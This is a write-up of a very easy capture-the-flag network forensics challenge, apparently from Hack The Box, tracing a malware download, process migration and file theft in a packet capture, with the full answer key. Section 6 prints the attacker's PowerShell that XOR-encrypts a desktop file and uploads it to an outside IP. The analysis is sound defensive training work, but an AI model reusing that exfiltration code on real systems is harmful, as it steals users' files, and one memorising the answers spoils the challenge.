# CincoDeTiburon — Sherlock Writeup

> Difficulty: Very Easy  
> Category: Network forensics / PCAP analysis  
> Archive password: `hacktheblue`

## Scenario

Blue downloaded and executed a malicious file while a packet capture was running. The attacker later migrated the process and exfiltrated a file. The goal is to identify the download source, process information, exfiltration destination, encryption key, and the secret in the stolen document.

## 1. Extracting the capture

I first listed the available files:

```bash
rg --files -g '*'
```

The Sherlock archive was `CincoDeTiburon.zip`. I checked its contents and extracted it with the supplied password:

```bash
unzip -l CincoDeTiburon.zip
unzip -P hacktheblue -q CincoDeTiburon.zip -d CincoDeTiburon
```

The archive contained the following capture:

```text
CincoDeTiburon/CincoDeTiburon.pcapng
```

## 2. Identifying the hosts

I reviewed the IPv4 conversations to identify the victim and suspicious external hosts:

```bash
tshark -r CincoDeTiburon/CincoDeTiburon.pcapng -q -z conv,ip
```

The victim was `10.0.0.34`. The address `209.94.62.96` appeared in the suspicious HTTP activity.

## 3. Finding the malicious download

I displayed HTTP requests with their hosts, URIs, and methods:

```bash
tshark -r CincoDeTiburon/CincoDeTiburon.pcapng \
  -Y 'http' -T fields \
  -e frame.time -e ip.src -e ip.dst \
  -e http.host -e http.request.uri -e http.request.method
```

The relevant request was:

```text
GET /download/RobRunAimBot.exe HTTP/1.1
Host: www.w3ch43t3rz.com:1234
```

Therefore, the download site was `www.w3ch43t3rz.com` and the malicious filename was `RobRunAimBot.exe`.

I exported the HTTP objects for further inspection:

```bash
mkdir -p /tmp/cdt
tshark -r CincoDeTiburon/CincoDeTiburon.pcapng \
  --export-objects http,/tmp/cdt
```

The executable could then be inspected with:

```bash
strings -a /tmp/cdt/RobRunAimBot.exe
```

The executable contained `10.0.0.6`, which was the IP address used by the malware for its connection. This is separate from the web server used to download the file.

## 4. Investigating the process

The PCAP also contains process telemetry. I located frames containing the malware filename:

```bash
tshark -r CincoDeTiburon/CincoDeTiburon.pcapng \
  -Y 'frame contains 52:6f:62:52:75:6e:41:69:6d:42:6f:74:2e:65:78:65' \
  -T fields -e frame.number -e frame.time -e frame.len
```

The process creation record was frame `23430`. I displayed it in hexadecimal form:

```bash
tshark -r CincoDeTiburon/CincoDeTiburon.pcapng \
  -Y 'frame.number==23430' -x
```

The record contained:

```text
RobRunAimBot.exe
C:\Users\Blue\Downloads\RobRunAimBot.exe
...
05 00 04 00 b0 20 00 00
...
09 00 08 00 54 41 24 b9 54 d6 ee 18
```

The process identifier in the record was `0x2b9c`, or decimal `11164`. The parent process identifier was `0x20b0`, or decimal `8368`. The corresponding parent process record identified the process as Firefox.

```text
Malicious PID: 11164
Parent process: firefox.exe
Parent PID: 8368
```

The process start timestamp is stored as an eight-byte Unix-nanosecond value. I converted it to UTC using Python:

```bash
python3 - <<'PY'
from datetime import datetime, timezone

value = int('18eed654b9244154', 16)
print(datetime.fromtimestamp(value / 1e9, timezone.utc))
PY
```

This produced:

```text
2026-12-07 02:02:40 UTC
```

## 5. Detecting process migration

I searched for the process record containing `explorer.exe`:

```bash
tshark -r CincoDeTiburon/CincoDeTiburon.pcapng \
  -Y 'frame contains 65:78:70:6c:6f:72:65:72:2e:65:78:65' \
  -T fields -e frame.number -e frame.time -e frame.len
```

The record showed that the attacker migrated the malicious activity to `explorer.exe`. Its PID was `0x1248`, which is decimal `4680`.

```text
explorer.exe:4680
```

## 6. Finding the exfiltration traffic

The capture contained a POST request to `/stash`. I extracted the request metadata and body with:

```bash
tshark -r CincoDeTiburon/CincoDeTiburon.pcapng \
  -Y 'http.request.uri=="/stash"' \
  -T fields \
  -e frame.number -e ip.src -e ip.dst \
  -e tcp.srcport -e tcp.dstport -e http.file_data
```

The exfiltration destination was:

```text
209.94.62.96:4321
```

The captured PowerShell command explained the operation:

```powershell
$k=[Text.Encoding]::ASCII.GetBytes('H3sN0tC0mingH0m3')
$d=[IO.File]::ReadAllBytes('C:\Users\Blue\Desktop\SECRET.txt')
for($i=0;$i -lt $d.Length;$i++){
  $d[$i]=$d[$i] -bxor $k[$i % $k.Length]
}
(New-Object Net.WebClient).UploadData(
  'http://209.94.62.96:4321/stash','POST',$d
)
```

This revealed the following:

- Exfiltrated file: `C:\Users\Blue\Desktop\SECRET.txt`
- Encryption method: repeating-key XOR
- Encryption key: `H3sN0tC0mingH0m3`

## 7. Decrypting the stolen document

I saved the POST body as hexadecimal data:

```bash
tshark -r CincoDeTiburon/CincoDeTiburon.pcapng \
  -Y 'http.request.uri=="/stash"' \
  -T fields -e http.file_data > /tmp/stash.hex
```

I then reversed the XOR operation:

```bash
python3 - <<'PY'
from pathlib import Path

ciphertext = bytes.fromhex(Path('/tmp/stash.hex').read_text().strip())
key = b'H3sN0tC0mingH0m3'

plaintext = bytes(
    byte ^ key[index % len(key)]
    for index, byte in enumerate(ciphertext)
)

print(plaintext.decode())
PY
```

The decrypted document contained:

```text
the installer password is 'MomStillThinksImGood123'
```

## Answers

| Task | Answer |
|---:|---|
| 1 | `www.w3ch43t3rz.com` |
| 2 | `RobRunAimBot.exe` |
| 3 | `10.0.0.6` |
| 4 | `11164` |
| 5 | `2026-12-07 02:02:40` UTC |
| 6 | `firefox.exe:8368` |
| 7 | `explorer.exe:4680` |
| 8 | `209.94.62.96:4321` |
| 9 | `C:\Users\Blue\Desktop\SECRET.txt` |
| 10 | `H3sN0tC0mingH0m3` |
| 11 | `MomStillThinksImGood123` |

## Conclusion

Blue downloaded `RobRunAimBot.exe` from `www.w3ch43t3rz.com`. The malware connected to `10.0.0.6`, ran as PID `11164`, and was launched by `firefox.exe` with PPID `8368`. The attacker migrated the process to `explorer.exe` with PID `4680`.

The attacker XOR-encrypted `C:\Users\Blue\Desktop\SECRET.txt` with `H3sN0tC0mingH0m3` and uploaded it to `209.94.62.96:4321`. Decrypting the captured data revealed the secret `MomStillThinksImGood123`.
